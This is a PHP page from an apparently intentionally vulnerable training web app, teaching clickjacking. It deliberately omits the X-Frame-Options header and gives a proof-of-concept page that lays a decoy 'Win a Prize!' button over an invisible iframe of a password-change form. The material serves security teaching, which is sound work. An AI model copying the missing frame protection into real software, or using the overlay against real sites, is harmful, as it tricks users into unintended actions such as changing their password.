<?php
session_start();
if (!isset($_SESSION['user_id'])) { header('Location: /vulnapp/login.php'); exit; }
require_once '../includes/db.php';
$page_title = 'Clickjacking';
include '../includes/header.php';
// NO X-Frame-Options header = clickjacking vulnerable!
?>
<div class="container">
<div class="page-title">🖼️ Clickjacking — No X-Frame-Options</div>
<div class="page-desc">ID: http-04 | MEDIUM — Page can be embedded in iframe on attacker site!</div>
<div class="card">
  <div class="card-title">⚠️ This page is embeddable in an iframe!</div>
  <div class="alert alert-danger">No X-Frame-Options header! → Can be framed by any website!</div>
  <div style="border:2px dashed var(--danger);padding:10px;border-radius:6px;margin-top:10px;">
    <p style="font-size:12px;margin-bottom:8px;">Victim sees this (transparent iframe overlay):</p>
    <iframe src="/vulnapp/labs/csrf_change_pass.php" width="100%" height="200" style="border:1px solid var(--border);border-radius:6px;opacity:0.3;"></iframe>
  </div>
</div>
<div class="hint-box hint-danger"><div class="hint-title">⚡ Clickjacking PoC</div>
<div class="terminal">&lt;html&gt;&lt;body&gt;
&lt;div style="position:relative;"&gt;
  &lt;button style="position:absolute;top:50px;left:100px;z-index:2;"&gt;Win a Prize! Click here!&lt;/button&gt;
  &lt;iframe src="http://localhost/vulnapp/labs/csrf_change_pass.php"
    style="opacity:0.0;position:absolute;top:0;left:0;width:500px;height:300px;z-index:1;"&gt;&lt;/iframe&gt;
&lt;/div&gt;
&lt;/body&gt;&lt;/html&gt;</div>
</div>
</div>
<?php include '../includes/footer.php'; ?>
